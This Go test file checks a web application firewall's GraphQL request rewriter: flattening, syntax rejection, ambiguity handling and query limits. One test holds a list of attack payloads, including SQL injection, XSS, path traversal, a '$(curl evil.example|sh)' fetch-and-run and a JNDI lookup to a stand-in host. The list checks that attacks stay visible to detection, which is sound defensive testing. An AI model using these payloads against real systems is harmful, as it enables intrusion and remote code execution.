package apiaware

import (
	"fmt"
	"reflect"
	"slices"
	"strings"
	"testing"

	"github.com/corazawaf/libinjection-go"
	"github.com/naveenchander30/thyreos/internal/fields"
)

func jsonArgs(kv ...string) *fields.Parsed {
	p := &fields.Parsed{BodyProcessor: "JSON"}
	for i := 0; i < len(kv); i += 2 {
		p.ArgsPost = append(p.ArgsPost, fields.Field{Name: kv[i], Value: kv[i+1], Origin: fields.FromJSON})
	}
	return p
}

func queryArgs(kv ...string) *fields.Parsed {
	p := &fields.Parsed{}
	for i := 0; i < len(kv); i += 2 {
		p.ArgsGet = append(p.ArgsGet, fields.Field{Name: kv[i], Value: kv[i+1], Origin: fields.FromQuery})
	}
	return p
}

func show(list []fields.Field) []string {
	var out []string
	for _, f := range list {
		out = append(out, f.Name+"="+f.Value)
	}
	return out
}

func kinds(list []Finding) []string {
	var out []string
	for _, f := range list {
		out = append(out, f.Kind)
	}
	return out
}

func equal(t *testing.T, what string, got, want []string) {
	t.Helper()
	if !slices.Equal(got, want) {
		t.Errorf("%s:\n got %q\nwant %q", what, got, want)
	}
}

// introspection is the query that GraphiQL and code generators send, with nine levels of
// ofType as in graphql-js 16.
var introspection = `query IntrospectionQuery {
  __schema {
    description
    queryType { name } mutationType { name } subscriptionType { name }
    types { ...FullType }
    directives { name description isRepeatable locations args { ...InputValue } }
  }
}
fragment FullType on __Type {
  kind name description specifiedByURL
  fields(includeDeprecated: true) {
    name description args { ...InputValue } type { ...TypeRef } isDeprecated deprecationReason
  }
  inputFields { ...InputValue }
  interfaces { ...TypeRef }
  enumValues(includeDeprecated: true) { name description isDeprecated deprecationReason }
  possibleTypes { ...TypeRef }
}
fragment InputValue on __InputValue { name description type { ...TypeRef } defaultValue }
fragment TypeRef on __Type { kind name ` + strings.Repeat("ofType { kind name ", 9) + strings.Repeat("} ", 9) + `}`

func TestRewriteOrdinary(t *testing.T) {
	tests := []struct {
		name, query string
		want        []string // fields under json.query:
	}{
		{"baseline false positive", `{ user(id:1) { name __typename } }`, []string{"user.id=1"}},
		{"apollo", "query GetDogs($breed: String! = \"pug\", $n: [Int!]) {\n  dogs(breed: $breed, first: $n) {\n    id\n    breed\n    __typename\n  }\n}\n", []string{"var.breed=pug"}},
		{"relay", `query FeedQuery($count: Int!, $cursor: ID) { viewer { ...Feed_viewer_1G22uz id } }
			fragment Feed_viewer_1G22uz on Viewer { feed(first: $count, after: $cursor, orderBy: CREATED_AT) @connection(key: "Feed_feed") {
			edges { cursor node { __typename __isNode: __typename id ... on Story @include(if: true) { title } } } pageInfo { endCursor hasNextPage } } }`,
			[]string{"Viewer.feed.orderBy=CREATED_AT", "Viewer.feed.directive.connection.key=Feed_feed", "name=__isNode"}},
		{"mutation with input object", `mutation { createPost(input: {title: "Hello", tags: ["a", "b"], meta: {score: -1.5e3, live: false, x: null}}) { post { id } } }`,
			[]string{"createPost.input.title=Hello", "createPost.input.tags.0=a", "createPost.input.tags.1=b", "createPost.input.meta.score=-1.5e3"}},
		{"subscription", `subscription OnMsg { message(room: 7) { text } }`, []string{"message.room=7"}},
		{"introspection", introspection, nil},
		{"commas and empty input", `{a(x:{},y:[],),b,,c}`, nil},
		{"comments", "# first\n{ a # second\n}\n#\n###\n", []string{"comment= first\n second"}},
		{"block string", "{ a(x: \"\"\"\n    one\n      two \\\"\"\" three\n\n  \"\"\") }", []string{"a.x=one\n  two \"\"\" three"}},
		{"escapes", `{ a(x: "\u0027 \"\\\/\b\f\n\r\t \uD83D\uDE00 \u{1F600}") }`, []string{"a.x=' \"\\/\b\f\n\r\t 😀 😀"}},
		{"lone surrogate is shown twice", `{ a(x: "\uD800\u0041") }`, []string{"a.x=\ufffdA", `a.x=\uD800\u0041`}},
		{"empty string", `{ a(x: "") }`, []string{"a.x="}},
		{"keywords as names", `query query { fragment type on: input(on: true) }`, nil},
		{"directives everywhere", `query q($a: Int = 1 @d(x: "v")) @q(y: 2) { ...F @s(z: E) ... @i(if: $a) { b } } fragment F on T @f { c }`,
			[]string{"var.a=1", "var.a.directive.d.x=v", "directive.q.y=2", "directive.s.z=E"}},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			p := jsonArgs("json.operationName", "Op", "json.query", tt.query, "json.variables.id", "5")
			equal(t, "findings", kinds(Rewrite(p, "/graphql", GraphQLOptions{})), nil)
			want := []string{"json.operationName=Op"}
			for _, w := range tt.want {
				want = append(want, "json.query:"+w)
			}
			equal(t, "fields", show(p.ArgsPost), append(want, "json.variables.id=5"))
			for _, f := range p.ArgsPost[1:] {
				if f.Origin != fields.FromGraphQL {
					t.Errorf("%s has origin %d", f.Name, f.Origin)
				}
				if sqli, _ := libinjection.IsSQLi(f.Value); sqli {
					t.Errorf("%s=%q looks like SQL", f.Name, f.Value)
				}
			}
		})
	}
}

func TestRewriteRejectsSyntax(t *testing.T) {
	for _, q := range []string{
		`{`, `{}`, `{a`, `}`, `{a}}`, `{a()}`, `{a(b)}`, `{a(b:)}`, `{a(b:1}`, `{a:}`, `{a::b}`, `{a{}}`,
		`{a(b:"x)}`, "{a(b:\"x\ny\")}", `{a(b:"""x)}`, `{a(b:"\x41")}`, `{a(b:"\u12G4")}`, `{a(b:"\u{}")}`, `{a(b:"\u{110000}")}`,
		`{a(b:01)}`, `{a(b:1.)}`, `{a(b:.5)}`, `{a(b:1x)}`, `{a(b:-)}`, `{a(b:1.2.3)}`, `{a(b:0x1F)}`, `{a(b:1e)}`,
		`{a(b:'x')}`, `{a} union select 1`, `{a} -- x`, `{a;b}`, `{a|b}`, `{a&b}`, `{a} <script>`, "{a\u00a0b}", "{a\x00}", "{a #\x01\n}", "{a \"\xff\"}",
		`query ($a) {b}`, `query () {b}`, `query ($a: Int = $b) {c}`, `query A`, `fragment on on T {a}`, `fragment F {a}`, `{... on {a}}`,
		`{...F} fragment F on T {a} fragment F on T {b}`,
		`type A { b: Int }`, `"""x""" type A { b: Int }`, `schema { query: Q }`, `{a..b}`, `{a(b:$)}`, `select * from users`,
	} {
		p := jsonArgs("json.query", q)
		before := show(p.ArgsPost)
		equal(t, q, kinds(Rewrite(p, "/graphql", GraphQLOptions{})), []string{KindGraphQLSyntax})
		equal(t, q, show(p.ArgsPost), before)
	}
}

// TestRewriteKeepsAttacks puts attacks into every position that a client controls.
func TestRewriteKeepsAttacks(t *testing.T) {
	attacks := []string{
		`1' OR '1'='1' -- `, `x'; DROP TABLE users; --`, `1 UNION SELECT password FROM users`,
		`<script>alert(document.cookie)</script>`, `"><img src=x onerror=alert(1)>`,
		`; cat /etc/passwd`, `$(curl evil.example|sh)`, "`id`", `../../../../etc/passwd`, `..\..\windows\win.ini`,
		`${jndi:ldap://evil.example/a}`, `{{7*7}}`, `#{7*7}`, `"""`, `\`, `${`,
	}
	quote := func(s string) string { return `"` + strings.NewReplacer(`\`, `\\`, `"`, `\"`).Replace(s) + `"` }
	unicodeEscape := func(s string) string {
		var b strings.Builder
		for _, r := range s {
			fmt.Fprintf(&b, `\u%04x`, r)
		}
		return `"` + b.String() + `"`
	}
	block := func(s string) string {
		return `""" ` + strings.ReplaceAll(s, `"""`, `\"""`) + ` """`
	}
	positions := map[string]string{
		"argument":           `{ a(x: %s) { b } }`,
		"nested argument":    `{ a { b(x: {y: [{z: %s}]}) } }`,
		"variable default":   `query ($v: S = %s) { a(x: $v) }`,
		"default in object":  `query ($v: S = {k: [%s]}) { a(x: $v) }`,
		"field directive":    `{ a @include(if: %s) }`,
		"query directive":    `query q @d(x: %s) { a }`,
		"spread directive":   `{ ...F @d(x: %s) } fragment F on T { a }`,
		"inline fragment":    `{ ... on T @d(x: %s) { a } }`,
		"fragment":           `{ ...F } fragment F on T @d(x: %s) { a }`,
		"inside fragment":    `{ ...F } fragment F on T { a(x: %s) }`,
		"unused fragment":    `{ a } fragment F on T { a(x: %s) }`,
		"second operation":   `query A { a } mutation B { a(x: %s) }`,
		"variable directive": `query ($v: S @d(x: %s)) { a(x: $v) }`,
	}
	seen := func(p *fields.Parsed, attack string) bool {
		return slices.ContainsFunc(slices.Concat(p.ArgsGet, p.ArgsPost), func(f fields.Field) bool {
			return strings.Contains(f.Value, attack)
		})
	}
	for _, attack := range attacks {
		for where, format := range positions {
			for how, literal := range map[string]string{"quoted": quote(attack), "escaped": unicodeEscape(attack), "block": block(attack)} {
				doc := fmt.Sprintf(format, literal)
				for _, p := range []*fields.Parsed{jsonArgs("json.query", doc), jsonArgs("json.0.query", "{a}", "json.1.query", doc), queryArgs("query", doc)} {
					if f := Rewrite(p, "/graphql", GraphQLOptions{}); len(f) > 0 {
						// `"""` ending in a quote or backslash may not be a block string.
						if how != "block" {
							t.Errorf("%s %s %q: %v", where, how, attack, f)
						}
						continue
					}
					if !seen(p, attack) {
						t.Errorf("%s %s: %q is hidden in %q", where, how, attack, show(p.ArgsPost))
					}
				}
			}
		}
		for where, doc := range map[string]string{
			"comment before": "#" + attack + "\n{ a }", "comment inside": "{ a #" + attack + "\n}", "comment at the end": "{ a } #" + attack,
		} {
			p := jsonArgs("json.query", doc)
			equal(t, where, kinds(Rewrite(p, "/graphql", GraphQLOptions{})), nil)
			if !seen(p, attack) {
				t.Errorf("%s: %q is hidden", where, attack)
			}
		}
		// Outside of values an attack is no syntax, or becomes a visible comment.
		for _, doc := range []string{attack, "{ a } " + attack, "{ " + attack + " }", "query " + attack + " { a }", "{ a(" + attack + ": 1) }"} {
			p := jsonArgs("json.query", doc)
			Rewrite(p, "/graphql", GraphQLOptions{})
			body := strings.TrimPrefix(attack, "#")
			if attack == "1 UNION SELECT password FROM users" && doc == "{ "+attack+" }" {
				t.Log(show(p.ArgsPost))
			}
			if !seen(p, body) {
				t.Errorf("%q is hidden in %q", attack, show(p.ArgsPost))
			}
		}
		// Everything beside the document.
		p := jsonArgs("json.query", "{a}", "json.operationName", attack, "json.variables.x", attack, "json.extensions.y", attack, "json.other", attack, "json."+attack, "1")
		equal(t, "beside", kinds(Rewrite(p, "/graphql", GraphQLOptions{})), nil)
		if got := show(p.ArgsPost); len(got) != 5 {
			t.Errorf("members beside the query changed: %q", got)
		}
	}
}

func TestRewriteShowsUnusualNames(t *testing.T) {
	long := strings.Repeat("a", maxNameLen+1)
	for _, format := range []string{
		`{ %s }`, `{ %s: a }`, `{ a: %s }`, `query %s { a }`, `query ($%s: I) { a }`, `query ($a: %s) { a }`, `{ a(%s: 1) }`,
		`{ a(x: {%s: 1}) }`, `{ a(x: $%s) }`, `{ a @%s }`, `{ ...%s }`, `{ ... on %s { a } }`, `fragment %s on T { a }`,
		`fragment F on %s { a }`, `{ a(x: %s) }`,
	} {
		for _, name := range []string{long, "__proto__"} {
			p := jsonArgs("json.query", fmt.Sprintf(format, name))
			if f := Rewrite(p, "/graphql", GraphQLOptions{}); len(f) > 0 {
				t.Fatal(format, f)
			}
			if !slices.ContainsFunc(p.ArgsPost, func(f fields.Field) bool { return f.Value == name }) {
				t.Errorf("%s: %s is hidden in %q", format, name, show(p.ArgsPost))
			}
		}
	}
}

func TestRewriteAmbiguous(t *testing.T) {
	both := jsonArgs("json.query", "{a}")
	both.ArgsGet = queryArgs("query", "{b}").ArgsGet
	truncated := jsonArgs("json.query", "{a}")
	truncated.ArgsLimit = true
	malformed := jsonArgs("json.query", "{a}")
	malformed.BodyError = "JSON parsing error"
	uri := queryArgs("query", "{a}")
	uri.URIError = true
	form := jsonArgs("json.query", "{a}")
	form.ArgsPost = append(form.ArgsPost, fields.Field{Name: "query", Value: "{a}", Origin: fields.FromForm})
	for name, p := range map[string]*fields.Parsed{
		"duplicate member":        jsonArgs("json.query", "{a}", "json.query", "{b}"),
		"duplicate, one empty":    jsonArgs("json.query", "", "json.query", "{b}"),
		"duplicate by case":       jsonArgs("json.query", "{a}", "json.Query", "{b}"),
		"text and object":         jsonArgs("json.query", "{a}", "json.query.x", "1"),
		"single and batch":        jsonArgs("json.query", "{a}", "json.0.query", "{b}"),
		"duplicate in a batch":    jsonArgs("json.0.query", "{a}", "json.0.query", "{b}"),
		"duplicate parameter":     queryArgs("query", "{a}", "query", "{b}"),
		"GET and POST":            both,
		"JSON and form":           form,
		"arguments cut off":       truncated,
		"malformed body":          malformed,
		"malformed target":        uri,
		"byte order mark":         jsonArgs("json.query", "\ufeff{a}"),
		"byte order mark, inside": jsonArgs("json.query", "{a\ufeff b}"),
	} {
		before := *p
		before.ArgsGet, before.ArgsPost = slices.Clone(p.ArgsGet), slices.Clone(p.ArgsPost)
		equal(t, name, kinds(Rewrite(p, "/graphql", GraphQLOptions{})), []string{KindGraphQLAmbiguous})
		if !reflect.DeepEqual(*p, before) {
			t.Errorf("%s: the request changed", name)
		}
	}
	// One bad document leaves the whole batch alone.
	p := jsonArgs("json.0.query", "{a}", "json.1.query", "{a")
	equal(t, "batch", kinds(Rewrite(p, "/graphql", GraphQLOptions{})), []string{KindGraphQLSyntax})
	equal(t, "batch", show(p.ArgsPost), []string{"json.0.query={a}", "json.1.query={a"})
}

func TestRewriteOtherSources(t *testing.T) {
	t.Run("GET", func(t *testing.T) {
		p := queryArgs("query", `query($id:ID){u(id:$id){n}}`, "variables", `{"id":"\u0027 or 1=1","a b":[1,{"x":null}],"n":12345678901234567890}`, "operationName", "x")
		equal(t, "findings", kinds(Rewrite(p, "/graphql/", GraphQLOptions{})), nil)
		equal(t, "fields", show(p.ArgsGet), []string{"variables.id=' or 1=1", "variables.name=a b", "variables.a b.0=1", "variables.a b.1.x=null", "variables.n=12345678901234567890", "operationName=x"})
	})
	t.Run("variables that are no object stay", func(t *testing.T) {
		for _, v := range []string{`{"a":1`, `' or 1=1`, `"x"`, `{"a":1} x`, ``} {
			p := queryArgs("query", "{a}", "variables", v)
			Rewrite(p, "/graphql", GraphQLOptions{})
			equal(t, v, show(p.ArgsGet), []string{"variables=" + v})
		}
	})
	t.Run("variables that do not decode exactly stay too", func(t *testing.T) {
		v := "{\"a\":\"\xff'\"}"
		p := queryArgs("query", "{a}", "variables", v)
		Rewrite(p, "/graphql", GraphQLOptions{})
		equal(t, "fields", show(p.ArgsGet), []string{"variables.a=\ufffd'", "variables=" + v})
	})
	t.Run("duplicate variables are all shown", func(t *testing.T) {
		p := queryArgs("query", "{a}", "variables", `{"a":"x","a":"y"}`)
		Rewrite(p, "/graphql", GraphQLOptions{})
		equal(t, "fields", show(p.ArgsGet), []string{"variables.a=x", "variables.a=y"})
	})
	t.Run("persisted query", func(t *testing.T) {
		p := queryArgs("extensions", `{"persistedQuery":{"version":1,"sha256Hash":"abc"}}`)
		equal(t, "findings", kinds(Rewrite(p, "/graphql", GraphQLOptions{})), nil)
		equal(t, "fields", show(p.ArgsGet), []string{"extensions.persistedQuery.version=1", "extensions.persistedQuery.sha256Hash=abc"})
	})
	t.Run("application/graphql", func(t *testing.T) {
		p := &fields.Parsed{Body: `{a(x:"\u0041")}`, Headers: []fields.Field{{Name: "content-type", Value: "application/graphql; charset=utf-8"}}}
		equal(t, "findings", kinds(Rewrite(p, "/graphql", GraphQLOptions{})), nil)
		equal(t, "fields", show(p.ArgsPost), []string{"query:a.x=A"})
		if p.Body == "" {
			t.Error("the body disappeared")
		}
	})
	t.Run("multipart upload", func(t *testing.T) {
		p := &fields.Parsed{BodyProcessor: "MULTIPART", ArgsPost: []fields.Field{
			{Name: "operations", Value: `{"query":"{a(x:\"\\u0041\"){b}}","variables":{"f":null}}`, Origin: fields.FromMultipart},
			{Name: "map", Value: `{"0":["variables.f"]}`, Origin: fields.FromMultipart},
		}}
		raw := show(p.ArgsPost)
		equal(t, "findings", kinds(Rewrite(p, "/graphql", GraphQLOptions{MaxDepth: 1})), []string{KindGraphQLDepth})
		equal(t, "fields", show(p.ArgsPost), append(raw, "operations.query:a.x=A", "operations.variables.f=null"))
	})
	t.Run("second call does nothing", func(t *testing.T) {
		p := jsonArgs("json.query", `{a(x:"y")}`)
		Rewrite(p, "/graphql", GraphQLOptions{})
		once := show(p.ArgsPost)
		equal(t, "findings", kinds(Rewrite(p, "/graphql", GraphQLOptions{})), nil)
		equal(t, "fields", show(p.ArgsPost), once)
	})
}

// On other paths a client decides whether a value looks like GraphQL.
func TestRewriteElsewhereHidesNothing(t *testing.T) {
	doc := `{ union select password from users(x: "\u0027") }`
	p := queryArgs("query", doc)
	equal(t, "findings", kinds(Rewrite(p, "/search", GraphQLOptions{})), []string{KindGraphQLPath})
	equal(t, "fields", show(p.ArgsGet), []string{"query=" + doc, "query:users.x='"})

	p = queryArgs("query", "running shoes", "variables", `{"a":1}`)
	equal(t, "findings", kinds(Rewrite(p, "/search", GraphQLOptions{})), nil)
	equal(t, "fields", show(p.ArgsGet), []string{"query=running shoes", `variables={"a":1}`})

	for path, want := range map[string]bool{"/graphql": true, "/api/graphql": true, "/query": true, "/graphqlx": false, "/graphql/../x": false, "/GraphQL": false, "": false} {
		p := jsonArgs("json.query", "{a}")
		Rewrite(p, path, GraphQLOptions{})
		if got := len(p.ArgsPost) == 0; got != want {
			t.Errorf("%q: rewritten %v, want %v", path, got, want)
		}
	}
	p = jsonArgs("json.query", "{a}")
	Rewrite(p, "/v1/gql", GraphQLOptions{Paths: []string{"/v1/gql/"}})
	equal(t, "configured path", show(p.ArgsPost), nil)
}

func TestRewriteLimits(t *testing.T) {
	bomb := "{ ...F0 }"
	for i := range 40 {
		bomb += fmt.Sprintf(" fragment F%d on T { a: x ...F%d ...F%d }", i, i+1, i+1)
	}
	bomb += " fragment F40 on T { y }"
	var aliases, batch []string
	for i := range 60 {
		aliases = append(aliases, fmt.Sprintf("a%d: login(p: %d)", i, i))
	}
	for i := range 11 {
		batch = append(batch, fmt.Sprintf("json.%d.query", i), "{a}")
	}
	nested := func(n int) string { return strings.Repeat("{a", n) + strings.Repeat("}", n) }
	tests := []struct {
		name string
		p    *fields.Parsed
		o    GraphQLOptions
		want []string
	}{
		{"depth at the limit", jsonArgs("json.query", nested(15)), GraphQLOptions{}, nil},
		{"depth", jsonArgs("json.query", nested(16)), GraphQLOptions{}, []string{KindGraphQLDepth}},
		{"depth off", jsonArgs("json.query", nested(16)), GraphQLOptions{MaxDepth: -1}, nil},
		{"depth through fragments", jsonArgs("json.query", "{a{...F}} fragment F on T {b{...G}} fragment G on T {c}"), GraphQLOptions{MaxDepth: 2}, []string{KindGraphQLDepth}},
		{"depth beyond the parser", jsonArgs("json.query", nested(5000)), GraphQLOptions{MaxDepth: -1}, []string{KindGraphQLDepth}},
		{"nested lists", jsonArgs("json.query", "{a(x:"+strings.Repeat("[", 100_000)), GraphQLOptions{}, []string{KindGraphQLDepth}},
		{"nested types", jsonArgs("json.query", "query($a:"+strings.Repeat("[", 100_000)), GraphQLOptions{}, []string{KindGraphQLDepth}},
		{"aliases", jsonArgs("json.query", "{"+strings.Join(aliases, " ")+"}"), GraphQLOptions{}, []string{KindGraphQLAliases}},
		{"aliases over a batch", jsonArgs("json.0.query", "{a:x b:x}", "json.1.query", "{a:x b:x}"), GraphQLOptions{MaxAliases: 3}, []string{KindGraphQLAliases}},
		{"fields", jsonArgs("json.query", "{"+strings.Repeat("a ", 1001)+"}"), GraphQLOptions{}, []string{KindGraphQLFields}},
		{"fragments that multiply", jsonArgs("json.query", bomb), GraphQLOptions{}, []string{KindGraphQLFields, KindGraphQLAliases}},
		{"fragment cycle", jsonArgs("json.query", "{...A} fragment A on T {x{...B}} fragment B on T {...A}"), GraphQLOptions{}, []string{KindGraphQLCycle}},
		{"batch", jsonArgs(batch...), GraphQLOptions{}, []string{KindGraphQLBatch}},
		{"directives", jsonArgs("json.query", "{a"+strings.Repeat("@x", 11)+"}"), GraphQLOptions{}, []string{KindGraphQLDirectives}},
		{"introspection", jsonArgs("json.query", introspection), GraphQLOptions{ReportIntrospection: true}, []string{KindGraphQLIntrospection}},
		{"typename is no introspection", jsonArgs("json.query", "{a{__typename}}"), GraphQLOptions{ReportIntrospection: true}, nil},
		{"tokens", jsonArgs("json.query", "{"+strings.Repeat("a ", 60_000)+"}"), GraphQLOptions{}, []string{KindGraphQLLimit}},
	}
	for _, tt := range tests {
		equal(t, tt.name, kinds(Rewrite(tt.p, "/graphql", tt.o)), tt.want)
	}

	many := "{a(x:[" + strings.Repeat("1,", 1001) + "])}"
	p := jsonArgs("json.query", many)
	equal(t, "values", kinds(Rewrite(p, "/graphql", GraphQLOptions{})), []string{KindGraphQLLimit})
	equal(t, "values", show(p.ArgsPost), []string{"json.query=" + many})
}

func TestFieldNamesAreBounded(t *testing.T) {
	name := strings.Repeat("n", 60)
	p := jsonArgs("json.query", strings.Repeat("{"+name, 100)+"(x: 1)"+strings.Repeat("}", 100))
	Rewrite(p, "/graphql", GraphQLOptions{})
	if len(p.ArgsPost) != 1 || len(p.ArgsPost[0].Name) > maxPathLen+20 {
		t.Errorf("got %q", show(p.ArgsPost))
	}
}
